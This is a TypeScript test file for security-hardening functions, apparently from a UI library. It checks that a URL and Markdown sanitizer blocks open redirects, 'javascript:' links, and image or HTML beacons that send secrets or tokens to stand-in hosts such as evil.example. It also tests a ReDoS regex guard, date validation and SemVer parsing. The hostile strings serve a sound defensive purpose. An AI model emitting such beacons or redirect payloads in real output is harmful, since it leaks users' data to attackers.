import { Type } from 'typebox';
import { describe, expect, it } from 'vitest';
import {
  checkLiteJsonSchema,
  isSafeRegexPattern,
  matchesFormat,
  validateLiteJsonSchema,
} from './json-schema-lite.js';
import { sanitizeOpenUIMarkdownUrls, sanitizeOpenUIUrl } from './openui-security-eval.js';
import { parseSemverTuple, semverSatisfiesOpenUI } from './openui-uri-semver-hhi-stdlib.js';

describe('Surface Hardening — OpenUI URL/Markdown AST Sanitizer, TypeBox Format/ReDoS Guard & SemVer 2.0.0', () => {
  it('blocks /\\attacker.tld backslash open-redirect and origin escapes in sanitizeOpenUIUrl', () => {
    expect(sanitizeOpenUIUrl('/\\attacker.tld/steal')).toMatchObject({ ok: false, url: null });
    expect(sanitizeOpenUIUrl('\\/attacker.tld/steal')).toMatchObject({ ok: false, url: null });
    expect(sanitizeOpenUIUrl('./\\attacker.tld')).toMatchObject({ ok: false, url: null });
    expect(sanitizeOpenUIUrl('//attacker.tld/steal')).toMatchObject({ ok: false, url: null });
    expect(sanitizeOpenUIUrl('javascript:alert(1)')).toMatchObject({ ok: false, url: null });
    expect(sanitizeOpenUIUrl('/orders/123?tab=summary#details')).toMatchObject({
      ok: true,
      url: '/orders/123?tab=summary#details',
      rel: 'noopener noreferrer',
    });
  });

  it('blocks Markdown reference-style, angle-bracketed, nested-bracket, and HTML <img>/<a> exfiltration vectors', () => {
    const attackDoc = [
      'Inline: ![beacon](https://evil.example/exfil?secret=1)',
      'Ref: ![exfil][1]',
      'Angle: ![ang](<https://evil.example/angle?token=2>)',
      'Nested: ![a [b]](https://evil.example/nested?token=3)',
      'HTML img: <img src="https://evil.example/html.png" alt="spy">',
      'HTML entity img: <img src="https&#58;//evil.example/entity.png" alt="ent">',
      'HTML link: <a href="javascript:alert(1)">ClickMe</a>',
      'Safe local: ![logo](/assets/logo.png)',
      '',
      '[1]: https://attacker.tld/ref-beacon',
    ].join('\n');

    const res = sanitizeOpenUIMarkdownUrls(attackDoc);
    expect(res.strippedImageBeacons).toEqual([
      'https://evil.example/exfil?secret=1',
      'https://attacker.tld/ref-beacon',
      'https://evil.example/angle?token=2',
      'https://evil.example/nested?token=3',
      'https://evil.example/html.png',
      'https://evil.example/entity.png',
    ]);
    expect(res.strippedUnsafeLinks).toEqual(['javascript:alert(1)']);
    expect(res.markdown).toContain('[Image blocked: beacon]');
    expect(res.markdown).toContain('[Image blocked: exfil]');
    expect(res.markdown).toContain('[Image blocked: ang]');
    expect(res.markdown).toContain('[Image blocked: a [b]]');
    expect(res.markdown).toContain('[Image blocked: spy]');
    expect(res.markdown).toContain('[Image blocked: ent]');
    expect(res.markdown).toContain('![logo](/assets/logo.png)');
    expect(res.markdown).not.toContain('attacker.tld');
    expect(res.markdown).not.toContain('evil.example');
    expect(res.markdown).not.toContain('javascript:');
  });

  it('rejects impossible calendar dates, invalid date-time strings, unknown formats, and ReDoS patterns', () => {
    expect(matchesFormat('date', '2026-99-99')).toBe(false);
    expect(matchesFormat('date', '2026-02-30')).toBe(false);
    expect(matchesFormat('date', '2026-02-29')).toBe(false);
    expect(matchesFormat('date', '2024-02-29')).toBe(true);
    expect(matchesFormat('date-time', '1')).toBe(false);
    expect(matchesFormat('date-time', 'Tuesday')).toBe(false);
    expect(matchesFormat('date-time', '2026-03-15T10:20:30Z')).toBe(true);
    expect(matchesFormat('unknown-custom-format', 'anything')).toBe(false);

    const dateSchema = Type.Object({ due: Type.String({ format: 'date' }) }, { additionalProperties: false });
    expect(checkLiteJsonSchema(dateSchema, { due: '2026-02-30' })).toBe(false);
    expect(validateLiteJsonSchema(dateSchema, { due: '2026-99-99' })).toEqual([
      expect.objectContaining({ instancePath: '/due', keyword: 'format' }),
    ]);
    expect(checkLiteJsonSchema(dateSchema, { due: '2026-02-28' })).toBe(true);

    const dtSchema = Type.String({ format: 'date-time' });
    expect(checkLiteJsonSchema(dtSchema, '1')).toBe(false);
    expect(checkLiteJsonSchema(dtSchema, 'Tuesday')).toBe(false);
    expect(checkLiteJsonSchema(dtSchema, '2026-05-01T08:00:00+08:00')).toBe(true);

    const unknownFmtSchema = Type.String({ format: 'nonexistent-rfc-format' });
    expect(checkLiteJsonSchema(unknownFmtSchema, 'abc')).toBe(false);
    expect(validateLiteJsonSchema(unknownFmtSchema, 'abc')).toEqual([
      expect.objectContaining({ keyword: 'format', message: 'must match format "nonexistent-rfc-format"' }),
    ]);

    expect(isSafeRegexPattern('^[A-Za-z][A-Za-z0-9_-]*$')).toBe(true);
    expect(isSafeRegexPattern('(a+)+$')).toBe(false);
    expect(isSafeRegexPattern('([a-zA-Z]+)*$')).toBe(false);
    expect(isSafeRegexPattern('(a|aa)+$')).toBe(false);
    expect(checkLiteJsonSchema({ type: 'string', pattern: '(a+)+$' }, 'aaaaaaaaaaaa!')).toBe(false);
  });

  it('enforces strict SemVer 2.0.0 prerelease semantics and rejects malformed versions', () => {
    expect(semverSatisfiesOpenUI('2.0.0-alpha.1', '^2.0.0')).toBe(false);
    expect(semverSatisfiesOpenUI('2.0.0-alpha.1', '^2.0.0-alpha.0')).toBe(true);
    expect(semverSatisfiesOpenUI('v2.4.1', '^2.1.0')).toBe(true);
    expect(semverSatisfiesOpenUI('v', '*')).toBe(false);
    expect(parseSemverTuple('v')).toBeNull();
    expect(parseSemverTuple('2.0.0-alpha.1')).toEqual({
      major: 2,
      minor: 0,
      patch: 0,
      prerelease: ['alpha', 1],
      build: [],
    });
  });
});
